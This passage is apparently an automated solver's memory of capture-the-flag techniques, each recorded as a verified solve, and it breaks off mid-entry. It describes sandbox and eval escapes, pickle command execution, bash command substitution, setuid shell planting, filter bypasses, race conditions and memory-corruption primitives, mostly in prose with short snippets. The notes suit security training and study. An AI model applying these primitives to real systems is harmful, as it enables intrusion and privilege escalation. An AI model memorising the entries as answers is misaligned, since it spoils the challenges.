- 適用条件: 答えが一般知識で決まり、外部アクセスやファイル解析が不要な問題
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 同名ZIPエントリの全件走査（成功） — [出典](alpacahack-daily/duplicate-entry.md)

展開せず zipfile の infolist() で同名エントリを個別に読み、ダミーでない内容を選ぶ。

- 適用条件: 同名ファイルが多数格納され、展開ツールで一部しか残らないZIP
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Python 文字列 eval で名前マングリング後の private メソッドを呼ぶ（成功） — [出典](alpacahack-daily/private-method.md)

クラス内の __name は定義時に _Class__name へ変換される。eval される文字列では変換されないため、マングリング後の名前を直接指定すれば private メソッドを呼べる。

- 適用条件: 入力が eval(f"Obj.{input}") 相当で評価され、呼び出し形式以外の検証が弱いこと。対象クラス名が分かること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 正規表現で呼び出し形式のみ許可する検証の限界（成功） — [出典](alpacahack-daily/private-method.md)

\w+\(\) のような正規表現は関数呼び出しの形だけを確認し、呼ぶ名前の可視性や存在は確認しない。

- 適用条件: 許可判定が形式チェックだけで、評価対象の名前空間を制限していないサービス。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 公開モジュールの sys.modules 経由で os に到達（成功） — [出典](alpacahack-daily/youve-got-shlex-you-ve-got-shlex.md)

eval 名前空間に公開された標準モジュールが sys を属性として持つ場合、sys.modules["os"] で os を取得し system で任意コマンドを実行する。

- 適用条件: eval の名前空間に標準モジュール（shlex など）があり、その属性に sys が残っている。'_' や dunder の直接使用が禁止されているが文字列キーは許可されている。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### os.system の子プロセス出力を接続 stdout から回収（成功） — [出典](alpacahack-daily/youve-got-shlex-you-ve-got-shlex.md)

eval の戻り値が表示されない jail でも、os.system で起動したコマンドは親プロセスの stdout を継承するため、その出力をそのまま受け取れる。

- 適用条件: jail プロセスの stdout がネットワーク接続やパイプに接続されている。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 例外を第3の答えにした3値 oracle の3分探索（成功） — [出典](alpacahack-daily/true-or-false.md)

真偽しか返さない eval oracle でも、例外（ゼロ除算など）が別の表示になるなら3値の oracle として使える。区間の中央3分の1でだけ例外が起きる式を作ると、1回で log2(3) ビット得られ、3分探索で秘密の整数を特定できる。

- 適用条件: 式を評価して True/False/例外を区別して返すサービスで、問い合わせ回数が2分探索では足りない
- 根拠: official verdict: correct (verified solve recorded in the source run)

### java ランチャーの @argfile でファイルの中身をエラーに出させる（成功） — [出典](alpacahack-daily/anyrunner.md)

シェルも cat もない環境で java だけを実行できるとき、`java @/path/to/file` とすると、ランチャーがファイルを引数列として展開する。1語のファイルなら、それがメインクラス名として扱われ、クラスが見つからないというエラーメッセージに中身がそのまま表示される。

- 適用条件: 任意のコマンドを引数付きで実行でき（シェルなし）、java が使える。読みたいファイルの中身が空白を含まない短い文字列
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 生成手順から復元した既知平文による ZipCrypto 既知平文攻撃（成功） — [出典](alpacahack-daily/zen-zip-zen.zip.md)

暗号化 ZIP の生成スクリプトから、中のファイルの1つ（定型の出力など）の平文が分かる場合、無圧縮ならその平文と暗号文から Biham–Kocher 攻撃で ZipCrypto の内部鍵を復元できる。同じパスワードの他のエントリは、復元した初期状態でそのまま復号できる。CRC32 の一致で平文と結果を確かめる。

- 適用条件: ZipCrypto（AES ではない）で、12 バイト以上の連続した既知平文がある。圧縮されている場合は圧縮後のバイト列が既知である必要がある
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Jinja2 sandbox getitem: str subclass __str__ mismatch bypasses underscore check（成功） — [出典](alpacahack-daily/jinjail.md)

SandboxedEnvironment.getitem は安全確認を元の引数で、getattr を str(引数) で行う。__str__ を上書きした str サブクラスを属性名に使うと、検査は通る別名が実際には dunder 属性として解決される。

- 適用条件: Jinja2 SandboxedEnvironment で、テンプレートから __str__ を上書きした str サブクラスを作れる（filter や global として登録されたクラスなど）。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### initramfs (newc cpio) の静的走査による同梱ファイル抽出（成功） — [出典](alpacahack-daily/voyage.md)

カーネル CTF の initramfs.cpio は newc 形式の単純な連続構造なので、110 バイトのヘッダを読み、名前とファイルサイズで 4 バイト境界を揃えながら本体を切り出せば、カーネルを起動せずに中身を取り出せる。

- 適用条件: 配布物に newc 形式の initramfs が含まれ、必要なファイルが平文または単純な XOR で保護されている場合。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 同梱復号スクリプトの鍵を使った単一バイト XOR の逆算（成功） — [出典](alpacahack-daily/voyage.md)

配布された復号用スクリプトに鍵が書かれている場合、その鍵で暗号化済みファイルを直接 XOR すれば平文が得られる。ホスト上で challenge のプログラムを実行する必要はない。

- 適用条件: 暗号化ファイルの鍵と方式が配布物内のスクリプトに明示されている場合。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 既知ファイルヘッダによる XOR 鍵の逆算（成功） — [出典](alpacahack-daily/xored-png.md)

PNG のシグネチャと IHDR など固定の先頭バイトを既知平文として暗号文と XOR し、循環鍵を復元する。

- 適用条件: 鍵長が既知または推定可能で、暗号化対象が固定ヘッダを持つファイル形式であること。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### vm 空サンドボックスからの constructor.constructor によるホスト Function 取得（成功） — [出典](alpacahack-daily/vm1.md)

runInNewContext(code, {}) のグローバルの constructor.constructor はホスト側 Function になり、Function("return process...")() でプロセス環境へ到達できる。

- 適用条件: node:vm の runInNewContext/runInContext に、ホスト由来の prototype を持つ sandbox オブジェクトを渡している。入力コードを実行し結果が返る。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 実行結果を出力する jail でのプロトタイプ連鎖によるグローバル到達（成功） — [出典](alpacahack-daily/vm1.md)

サンドボックス内の式の戻り値がそのまま出力される場合、プロトタイプ連鎖で得た関数の戻り値（環境変数など）をそのまま表示させられる。

- 適用条件: eval 結果が標準出力に表示される jail。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### POSIX normpath の先頭 // 保持による完全一致フィルタのすり抜け（成功） — [出典](alpacahack-daily/catrunner-2.md)

abspath/normpath は先頭が正確に 2 つの / の場合にそれを残す。禁止対象の絶対パスを文字列比較で拒否する場合、// を前置した同一ファイルを指定すると比較をすり抜け、カーネルは同じファイルとして開ける。

- 適用条件: 入力が os.path.abspath 等で正規化された後に完全一致で拒否され、その結果を cat などの外部コマンドや open に渡す。シェルは介さず、実ファイルのパスを指定できる。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 正規化後の文字列比較による禁止リストの不備を確認する手順（成功） — [出典](alpacahack-daily/catrunner-2.md)

"/./x"、"/a/../x"、"//x" を abspath に通して結果を見比べ、正規化の差で比較を外れる表記を探す。

- 適用条件: パス入力の拒否判定が文字列比較で、正規化関数の出力を比べている場合。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 10進リテラルと乗算結果の浮動小数点差分の利用（成功） — [出典](alpacahack-daily/floating-equality.md)

float(s+"e9") と float(s)*1e9 は 2 進丸めの違いで一致しないことがあり、その差を条件に使えるチェッカーでは、差が閾値を超える短い入力を選ぶ。

- 適用条件: 2 つの浮動小数点計算結果の差を EPS と比較し、差が閾値以上のときに秘密を出すチェッカーで、入力が正規表現と長さで制限されている場合。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 識別子の NFKC 正規化で文字数制限下の組み込み関数名を作る（成功） — [出典](alpacahack-daily/super-short-system-exit.md)

文字数制限の eval 入力でも、NFKC で ASCII 名に変換される互換文字を使えば、短い式で組み込み関数（exit など）を呼べる。

- 適用条件: eval/exec で識別子が解釈され、入力長が code point 単位で制限されている。組み込み名へ正規化される互換文字の組み合わせが存在する。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### except SystemExit で成功出力する jail の捕捉条件を満たす（成功） — [出典](alpacahack-daily/super-short-system-exit.md)

SystemExit を except で捕まえて flag を表示する実装では、exit() 相当を評価できれば flag が出る。

- 適用条件: eval 結果や例外の種類で分岐し、SystemExit 捕捉時だけ出力する。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### mode 入れ替えで root 所有シェルに setuid を移植する（成功） — [出典](alpacahack-daily/chmod-swapper.md)

root が chmod(A, mode_B) と chmod(B, mode_A) を行うサービスでは、A に sh、B に setuid の通常ファイルを指定して A を 4755 にできる。その後の低権限シェルが setuid のシェルとして root の euid で動く。

- 適用条件: root が任意パスの mode を入れ替えてから低権限でシェルを起動する。入力パスが拒否リストの文字列判定だけで守られ、setuid の mode を持つ既存ファイルを指定できる。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 拒否リストを resolve 後のパスで判定する前提の確認（成功） — [出典](alpacahack-daily/chmod-swapper.md)

resolve() で symlink を解決した後の文字列だけを禁止リストと照合する場合、禁止対象の inode を別名で指す経路（hardlink、race など）が無いか確認する。今回は race の足場が無く、mode 移植の方が単純だった。

- 適用条件: 入力パスが resolve されてから chmod まで同じ文字列で扱われる。事前に書き込み可能なディレクトリや別名が無い。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 安定ソートによる状態遷移の追跡（成功） — [出典](alpacahack-daily/rps-game.md)

乱数キーでの sorted は安定ソートのため、出力先頭の遷移が有限状態の連鎖になる。観測から状態分布を追跡して次の出力を予測する。

- 適用条件: 乱数で並べ替えられるが並べ替え元が前回の結果であり、状態が小さい有限集合である場合
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 閾値型ゲームでの予測勝率最大化（成功） — [出典](alpacahack-daily/rps-game.md)

勝利数が閾値以上でフラグが出るゲームでは、毎ラウンドの予測確率が最大の手を出すことで平均勝率が閾値を上回る。失敗時は接続をやり直す。

- 適用条件: 各接続が独立したゲームで、必要勝率が予測可能な確率より低い場合
- 根拠: official verdict: correct (verified solve recorded in the source run)

### CPython 小整数キャッシュの digit を /proc/self/mem で書き換える（成功） — [出典](alpacahack-daily/flag-printer-20xx.md)

id(0) から既知オフセットにある小整数オブジェクトの ob_digit を 1 バイト書き換え、ループ境界や添字の値を変える。

- 適用条件: id(0) などのアドレスが漏えいし、/proc/self/mem への 1 バイト書き込みが可能な Python プロセス。小整数は 64bit CPython でおおむね 32 バイト間隔。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 上限と添字が同じ整数の衝突を避けて分割読み出しする（成功） — [出典](alpacahack-daily/flag-printer-20xx.md)

range の上限に使う整数を書き換えると、同じ値の添字位置も変わる。添字 k のオブジェクトを別の値に書き換えるか、上限側を書き換えるかを 1 回ずつ選び、2 接続で結合する。

- 適用条件: 1 回の書き込みしか許されず、書き込み対象のオブジェクトが上限と添字の両方に使われる場合。負の添字は str の添字として有効な場合に限る。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### IEEE 754 decimal cohorts: equal value, different encoding（成功） — [出典](alpacahack-daily/decimal-float-101-0-decimal-float-101.0.md)

_Decimal64 などの十進浮動小数点は正規化されないため、係数×10・指数-1 の別表現が同じ値になる。値の比較は等しく、バイト比較は異なる入力を作れる。

- 適用条件: 十進浮動小数点の値の等価とビット表現の差を両方要求するチェック。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Read the explicitly provided test candidate and check the official verifier（成功）
<!-- munin:ee0b2fc337f1b857 -->

Read the explicitly provided test candidate and check the official verifier. Require an explicit official boolean verdict before marking the run solved.

- 適用条件: The current evidence supports the indicated static decoding or analysis method.

### Peel whitespace-tolerant Base64 layers then decode a uuencoded payload（成功）
<!-- munin:5ae7e01b2c438527 -->

Peel whitespace-tolerant Base64 layers then decode a uuencoded payload. Require an explicit official boolean verdict before marking the run solved.

- 適用条件: The current evidence supports the indicated static decoding or analysis method.

### Decode a Basic Authorization field recovered from an offline packet capture（成功）
<!-- munin:f4a2749f4571e604 -->

Decode a Basic Authorization field recovered from an offline packet capture. Require an explicit official boolean verdict before marking the run solved.

- 適用条件: The current evidence supports the indicated static decoding or analysis method.

### Identify the standard name for the script interpreter directive from its syntax（成功）
<!-- munin:fb4c2482a4917d83 -->

Identify the standard name for the script interpreter directive from its syntax. Require an explicit official boolean verdict before marking the run solved.

- 適用条件: The current evidence supports the indicated static decoding or analysis method.

### Decrypt RSA after verifying the supplied factors and decode the padded integer as bytes（成功）
<!-- munin:2f8bdf44d03db2cd -->

Decrypt RSA after verifying the supplied factors and decode the padded integer as bytes. Require an explicit official boolean verdict before marking the run solved.

- 適用条件: The current evidence supports the indicated static decoding or analysis method.

### カーソル移動エスケープで描かれた文字を端末エミュレーションで復元する（成功） — [出典](alpacahack-daily-2026-02/dancing-cursor.md)
<!-- munin:f487d9e1fdeb79b6 -->

書き込み位置を記録しながら再生すると、画面上の最終状態ではなく上書き前の文字も取り出せる。

- 適用条件: 出力に ESC [ A/B/C/D などが多く、表示と実際の文字順が違う
- 根拠: official verdict: correct (verified solve recorded in the source run)

### bash の算術展開に渡る入力で配列添字のコマンド置換を使う（成功） — [出典](alpacahack-daily-2026-02/the-world.md)
<!-- munin:2d0fd664bc557aac -->

$(( x )) の中の a[$(cmd)] は cmd を実行する。set -u では既存の変数名を添字の土台に使う。

- 適用条件: read した値を $(( )) で計算している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 分割代入パターンから束縛値を指定どおりにする JSON を逆生成する（成功） — [出典](alpacahack-daily-2026-02/destructuring.md)
<!-- munin:b44f46092437c249 -->

パターンの構造（配列の穴、オブジェクトのキー、入れ子）をたどって値を配置すれば、束縛を自由に決められる。

- 適用条件: 入力 JSON を分割代入し、束縛変数の値を検査している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### pickle.loads への入力で __reduce__ によるコマンド実行を行う（成功） — [出典](alpacahack-daily-2026-02/pickle-loader.md)
<!-- munin:ab8c0b2bc891c08c -->

GLOBAL posix.system と REDUCE を含む pickle は loads の時点でコマンドを実行する。

- 適用条件: 信頼できない入力をそのまま pickle.loads している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### Python と JavaScript の辞書キーの違いで分岐するポリグロット（成功） — [出典](alpacahack-daily-2026-02/pyjs.md)
<!-- munin:ac8de98e46bc5064 -->

Python は 1 == True でキーが衝突し、JavaScript はキーを文字列化する。eval で各言語の文を実行できる。

- 適用条件: 1 行のコードを Python と Node の両方で実行して出力を検査する
- 根拠: official verdict: correct (verified solve recorded in the source run)

### zlib の圧縮サイズのオラクルで、複数の問い合わせの集計で同点を崩す（成功） — [出典](alpacahack-daily-2026-02/compressor.md)
<!-- munin:f332bc149b87acdb -->

1 回の比較では 1 バイト未満の差がハフマン符号に埋もれる。接尾辞や位置合わせを変えた複数の問い合わせのサイズを合計すると判別できる。

- 適用条件: secret + 入力 の圧縮後の長さだけが分かる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### TCP の半閉じで改行なしの入力を readline に渡す（成功） — [出典](alpacahack-daily-2026-02/nc-magic.md)
<!-- munin:fca46720bddf6dc4 -->

送信側だけを閉じると相手の readline は改行なしで返る。応答は受信側で受け取れる。

- 適用条件: readline の結果を改行なしの値と比較している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 正規表現の照合時間をオラクルにする（ReDoS）（未確定） — [出典](alpacahack-daily-2026-02/hit-and-hit.md)
<!-- munin:e6a419bedcb73dcf -->

先読みで条件を付け、満たすときだけ入れ子の量指定子で照合を指数的に遅くすると、1 文字ずつ情報が漏れる。

- 適用条件: 正規表現を送れて結果は返らないが、応答時間が観測できる
- 失敗理由: ネットワークの揺らぎで判定が不安定
- 根拠: no verified outcome in the source run

### 書き込める .git/config の clean フィルタでファイルを blob に取り込む（成功） — [出典](alpacahack-b-side/git-note.md)
<!-- munin:d4f1cd73dce881c4 -->

clean フィルタはステージング時に任意のコマンドを実行し、その出力を blob にする。reset や checkout で作業ツリーに戻せば中身を読める。

- 適用条件: リポジトリ内の任意のパス（.git を含む）に書けて、アプリが git add/commit/reset を実行する
- 根拠: official verdict: correct (verified solve recorded in the source run)

### シェルごとの引用規則の違いで shlex.quote を抜ける（成功） — [出典](alpacahack-b-side/uouo-fish-jail.md)
<!-- munin:085d71fea8d3824f -->

shlex.quote は POSIX sh の規則で引用する。fish は単一引用符内の \' と \\ をエスケープとして解釈するので、同じ文字列でも引用の終わる位置がずれる。

- 適用条件: POSIX 向けにエスケープした文字列を、fish など規則の違うシェルに渡している
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 削除済みファイルの内容を実行中プロセスのメモリから回収する（成功） — [出典](alpacahack-b-side/vanished.md)
<!-- munin:e6568c1c7d162d34 -->

ファイルを消しても、読み込んだプロセスのメモリには値が残る。同じユーザーなら /proc/PID/maps と /proc/PID/mem でヒープを読み、オブジェクトの形（長さなど）で候補を絞れる。

- 適用条件: 秘密を読み込んだプロセスが生きたまま、同じユーザーのシェルが得られる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 作った瞬間にファイルが入る仮想ファイルシステムのディレクトリ（成功） — [出典](alpacahack-b-side/new-directory.md)
<!-- munin:880cea7d8bcbc5d7 -->

cgroupfs（cgroup v2）では mkdir すると cgroup.procs などの制御ファイルが自動で作られる。sysfs や configfs にも似た挙動がある。

- 適用条件: 新しいディレクトリが空でないことを求められ、root で書き込める cgroup などの仮想ファイルシステムがある
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 制約付き割当問題をペナルティ付き焼きなましで解く（成功） — [出典](mod-u25-2026/14-装備品調達ライフサイクル最適化.md)
<!-- munin:e2bae1d98329d811 -->

単独で判定できる制約（品質下限など）は候補から除外し、組合せ制約（排他・依存・予算・CPM 工期）は違反量に重みを付けて目的関数に加える。1 変数変更の近傍で焼きなましを回し、違反ゼロの最良解を提出する。

- 適用条件: 選択肢の割当と依存関係を持つスケジューリング・調達系の最適化を、判定サーバが閾値で受理する形式のとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 埋め込み表の行数から UI に出ない隠しクラスを見つける（成功） — [出典](mod-u25-2026/10-ラッキーセブン.md)
<!-- munin:b072bc7ea57c42e2 -->

条件付き生成モデルの重みを読み、クラス埋め込みの行数が公開されているラベル数より多ければ、余分なラベルで生成を試す。

- 適用条件: クラス条件付きの生成モデルが重みごと配布され、ラベル範囲が文書で示されているとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 推論ランタイムがない環境で UNet/DDIM を numpy 再実装し、元実装と出力照合する（成功） — [出典](mod-u25-2026/10-ラッキーセブン.md)
<!-- munin:d96ff91d512c62e5 -->

safetensors から重みを読み、配布コードに沿って UNet と DDIM を numpy で書き直す。ONNX 版など別実装と中間出力を比較して一致を確認してから、ラベル・シードを振って生成する。

- 適用条件: sandbox に PyTorch などがなく、モデルが小規模で CPU でも回せるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 題名の数字に対応するシードで生成モデルのトリガを探す（成功） — [出典](mod-u25-2026/10-ラッキーセブン.md)
<!-- munin:cf0003b3de8c6292 -->

題名や README に出てくる数字（同じ数字の繰り返しなど）をシードとして各ラベルで生成し、通常と違う出力が出る組合せを探す。

- 適用条件: 生成モデルにシード依存のバックドアが疑われ、題名に数字のヒントがあるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 断片が揃う前に区切り文字を推測して提出する（失敗） — [出典](mod-u25-2026/10-ラッキーセブン.md)
<!-- munin:ee1609bc8c8e69da -->

隠しクラスから得た 2 断片の間に下線を補って提出したが不正解だった。残りの断片が別の条件（シード）で出る設計だった。

- 適用条件: flag が複数の生成結果に分かれて描かれている問題。
- 失敗理由: 断片が不足しており、区切り文字の位置を推測で決めた。README の「下線は一つ」という条件を満たす断片をすべて集めてから組み立てるべきだった。
- 根拠: observed failed attempt in the source run: 断片が不足しており、区切り文字の位置を推測で決めた。README の「下線は一つ」という条件を満たす断片をすべて集めてから組み立てるべきだった。

### 植生・土壌・公用車両から撮影地域を絞り、公的発表で訓練相手部隊を確認する（成功） — [出典](mod-u25-2026/3-監査対象-ある投稿写真.md)
<!-- munin:fb6622d19c40e332 -->

写真内の植生、土壌の色、警察車両の塗装、建築様式から国・地域を推定し、その地域での共同訓練を官公庁の報道発表で検索して、受け入れ部隊の正式名称と略称を一次資料で確かめる。

- 適用条件: SNS 写真などから訓練・行事の参加先を特定する OSINT で、EXIF 等の直接的な位置情報がないとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 受動観測フレームから CRC パラメータとフィールド定義を総当たりで確定する（成功） — [出典](mod-u25-2026/15-観察と狙撃.md)
<!-- munin:a3faee73466b4ac6 -->

観測した複数フレームに対し、長さフィールドの意味（全長かペイロード長か）を照合し、CRC-16 の多項式・初期値・入出力反転・最終 XOR・格納順を総当たりして全フレームで一致する組合せを採用する。

- 適用条件: 独自シリアルプロトコルの仕様書が不正確で、実通信を受動的に観測できるとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 共有バスでマスタ応答直後の隙間に送信し、範囲問い合わせを二分探索する（成功） — [出典](mod-u25-2026/15-観察と狙撃.md)
<!-- munin:32fc1fc3ba6d9e8e -->

マスタのポーリング周期を観測し、応答フレームの直後だけ送信して衝突を避ける。範囲指定の存在確認コマンドがあれば二分探索で対象アドレスを特定する。

- 適用条件: マルチドロップバスに後から参加し、未知の機器アドレスを探すとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 確認と更新の間に待ちがある承認処理へ同時リクエストを送る（成功） — [出典](mod-u25-2026/16-刹那の偽証.md)
<!-- munin:597b244bb0fd3660 -->

サーバが使用済みフラグを確認してから遅延を挟んで更新する場合、事前に必要なトークンや nonce をそろえたうえで、複数接続から同一時刻にリクエストを送り、両方を確認段階で通過させる。

- 適用条件: ソースが読めて TOCTOU の窓（sleep、I/O 待ち）が確認でき、同じセッションへの並行接続が可能なとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### TAG ブロック付き AIS ログを重複除去して速度異常を検出する（成功） — [出典](mod-u25-2026/23-虚航.md)
<!-- munin:70d20f3a5f18f82d -->

TAG と NMEA の両チェックサムを検証し、type 1 位置報告をデコードする。局間の同一電文を除き、全ファイルを受信時刻で一本化してから、MMSI ごとに haversine 距離と時間差で速度を計算し閾値超えを列挙する。

- 適用条件: 複数局・複数日の AIS NMEA ログから、なりすましや位置偽装の痕跡を探すとき。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 書き込み可能レジスタの各バイト掃引で応答検査の回避を試す（失敗） — [出典](mod-u25-2026/25-インターロックを騙せ.md)
<!-- munin:bde3f45dbb1378a1 -->

センサレジスタのフラグバイトや校正値を総当たりで書き換え、そのたびに新しいチャレンジを取得して任意の応答を送り、結果コードが変わるかを見る。

- 適用条件: 応答関数が不明で、装置側に状態を変えられるレジスタがあるとき。
- 失敗理由: どの組み合わせでも結果コードは応答不正のままで、検査自体を迂回する経路は無かった。
- 根拠: observed failed attempt in the source run: どの組み合わせでも結果コードは応答不正のままで、検査自体を迂回する経路は無かった。

### reflog が残ると gc 後も消したコミットが packfile に残る（成功） — [出典](alpacahack-daily-未解答-2026-12-01/git-gc.md)
<!-- munin:601a4df105afe6b4 -->

reset で消したコミットも reflog から到達可能なら git gc で削除されず、packfile に圧縮されて残る。packfile を直接読めば blob を取り出せる。

- 適用条件: 配布された .git で履歴の書き換えと gc が行われ、logs/HEAD などの reflog が残っている
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 負の添字で同じ要素を指すと xor-swap は要素を 0 にする（成功） — [出典](alpacahack-daily-未解答-2026-12-01/optimal-sort.md)
<!-- munin:db85cc012d958684 -->

xor-swap は i と j が同じ記憶位置だと値を 0 にする。i != j の検査だけなら、負の添字 i-n で同じ要素を指定してすり抜けられる。

- 適用条件: Python のリストに対し、添字の範囲を検査せずに xor-swap を行う
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 往復の多い遠隔操作は送信をまとめて時間を節約する（成功） — [出典](alpacahack-daily-未解答-2026-12-01/optimal-sort.md)
<!-- munin:bbe1666a9a725f3a -->

1 操作ごとに応答を待つと往復時間が積み重なる。結果が途中で変わり得ない区間は入力をまとめて送り、変わり得る終盤だけ 1 回ずつ確かめる。

- 適用条件: 数千回の対話が必要で、途中で終了条件が満たされる可能性が低いことを計算できる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 先読みで門を作り、当たりのときだけ ReDoS を起こす（成功） — [出典](alpacahack-daily-未解答-2026-12-01/hit-and-hit.md)
<!-- munin:3f51a6c94adf87d8 -->

照合時間しか分からない正規表現オラクルでは、(?=.{p}[C]) の先読みの後に指数的な後戻りを置く。文字が C に入るときだけ時間がかかるので、文字クラスの二分探索で 1 文字ずつ求まる。網の揺らぎより十分大きい差（1 秒程度）になるよう N を較正し、閾値の近くでは多数決をとる。

- 適用条件: 任意の正規表現を秘密文字列に対して実行させられ、結果は返らないが応答時間は観測できる
- 根拠: official verdict: correct (verified solve recorded in the source run)

### bash に既存のテキストファイルを読ませてコマンドを起動する（成功） — [出典](alpacahack-daily-未解答-2026-12-01/bash-runner.md)
<!-- munin:1cb44e0d21ed2fbe -->

bash <ファイル> は失敗した行を飛ばして次の行を実行するので、シェルやインタプリタのパスを行として含むテキスト（/etc/shells、/proc/self/comm、dpkg の .list、man ページ）を渡せば任意コマンドの実行につながる。

- 適用条件: 任意の既存ファイルのパスを bash に渡せるが、ファイルの作成はできない
- 根拠: 公開 writeup の解法 1 を本番で再現し正解

## pwn

### printf leak -> libc base -> environ for stack secrets（成功） — [出典](alpacahack-daily/what-is-my-p-what-is-my-pointer-2.md)

An arbitrary-read primitive plus a leaked libc function pointer lets you compute the libc base (leak - symbol_offset), then read the libc `environ` global (base + environ_offset) to obtain the stack address of the envp array, walk it, and read any environment string (e.g. a flag passed via an env var). Offsets come from the exact target libc, which for a pinned Docker base can be extracted from that image.

- 適用条件: A loop/arbitrary read where you supply an address and get its contents, a leaked libc pointer, and a secret stored in the environment or elsewhere reachable from a libc global.

### malloc(huge)->NULL then OOB index for absolute read（成功） — [出典](alpacahack-daily/what-is-my-p-what-is-my-pointer-4.md)

When malloc(size) fails it returns NULL; a subsequent arr[index] then dereferences index*sizeof(elem) as an absolute address. Combined with a leaked target address, pick index=target//8 to read an arbitrary 8-byte-aligned word. If only one read per connection is allowed, reconnect and reassemble the secret across connections using each connection's fresh leak and known alignment.

- 適用条件: User-controlled allocation size that can force NULL, an unchecked signed index into the returned pointer, and a leaked absolute address of the secret.

### arch_prctl(ARCH_SET_FS) to relocate the stack-canary source（成功） — [出典](alpacahack-daily/fsbase-modif-fsbase-modification.md)

If the program lets you set the FS base (arch_prctl ARCH_SET_FS) before a canaried function runs, the canary read at %fs:0x28 comes from an attacker-chosen address. Point FS so that FS+0x28 falls on a qword whose value you know (e.g. a zero-initialised .bss slot in a no-PIE binary => canary 0). Then a stack overflow can overwrite the return address past a 'known' canary and ret2win.

- 適用条件: User-controlled FS base via arch_prctl before a stack-protected vulnerable function, plus a stack buffer overflow and a win()/one-gadget.

### Leak AT_RANDOM via getauxval to recover the stack canary（成功） — [出典](alpacahack-daily/auxiliary-ve-auxiliary-vectors-are-our-friends.md)

glibc derives __stack_chk_guard from the 8 bytes at the AT_RANDOM auxiliary vector (with the least-significant byte forced to 0x00). If the program exposes getauxval(type) and lets you read memory at the returned pointer, query AT_RANDOM (25), read its 16 bytes, and the canary is bytes[0:8] with byte0 zeroed. Then overflow past the known canary to ret2win.

- 適用条件: A primitive that returns getauxval(user_type) and reads memory at that address, plus a canaried stack overflow and a win gadget.

### 境界チェックのない関数ポインタ配列 index で saved RIP を呼び出させる（成功） — [出典](alpacahack-daily/func-array.md)

スタック上の関数ポインタ配列を未検証 index で読み出して call する実装では、配列先頭から saved RIP までの距離 (8 バイト単位) を index に指定すると、呼び出し元の戻り先アドレスを関数として呼べる。戻り先の直後に win 相当の呼び出しがある構造なら、それだけで目的コードに到達する。

- 適用条件: 関数ポインタ配列がスタック上にあり index の上限チェックがない。rbp 相対オフセットが disassembly で読める。戻り先や近傍のスタック値に有用なコードアドレスがある (non-PIE なら確実)。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### signed index の上限のみの検査を負数と乗算 wrap で回避し saved RIP を書き換える（成功） — [出典](alpacahack-daily/bounds-checking.md)

`if (index >= N)` だけで検査される 64bit signed index は負数を通す。さらに idx*8 が 64bit で wrap することを使い、idx = k - 2^61 とすれば実効オフセット k*8 を任意に作れる。rbp 相対の store なら saved RIP (rbp+8) を狙い撃ちでき、canary 位置を避ければ検出されない。

- 適用条件: 配列書き込みの index が signed 64bit で、下限チェックがない。store 命令の rbp 相対変位が disassembly で分かる。書き込む値 (win アドレスなど) が既知 (non-PIE 等)。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### ret2win で関数プロローグを飛ばしてスタックアラインメントを保つ（成功） — [出典](alpacahack-daily/bounds-checking.md)

saved RIP を win 先頭に書き換えると rsp の 16 バイトアラインメントがずれ、libc 内の movaps などでクラッシュすることがある。endbr64 と push rbp を飛ばした win+5 (または ret ガジェットを挟む) で回避できる。

- 適用条件: 戻りアドレスを関数先頭に直接書き換える exploit で、呼び先が libc 関数を呼ぶ。x86-64 SysV ABI。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### RELRO の保護範囲がページ単位で切り捨てられる点を突いた GOT overwrite（成功） — [出典](alpacahack-daily/please-link-this.md)

PT_GNU_RELRO の読み取り専用化はページ単位で行われるため、.got.plt の末尾がページ境界を越えている場合、そのページに載った GOT エントリは Full RELRO でも書き込み可能のまま残る。セクションヘッダと RELRO セグメント範囲を比較して書ける GOT を特定し、system@plt などに向ける。

- 適用条件: 任意または相対の書き込みプリミティブがある。no-PIE または GOT アドレスが既知。.got.plt が RELRO 範囲の終端ページをはみ出している。
- 根拠: official verdict: correct (verified solve recorded in the source run)

### 負の配列 index による固定アドレスへの相対書き込み（成功） — [出典](alpacahack-daily/please-link-this.md)

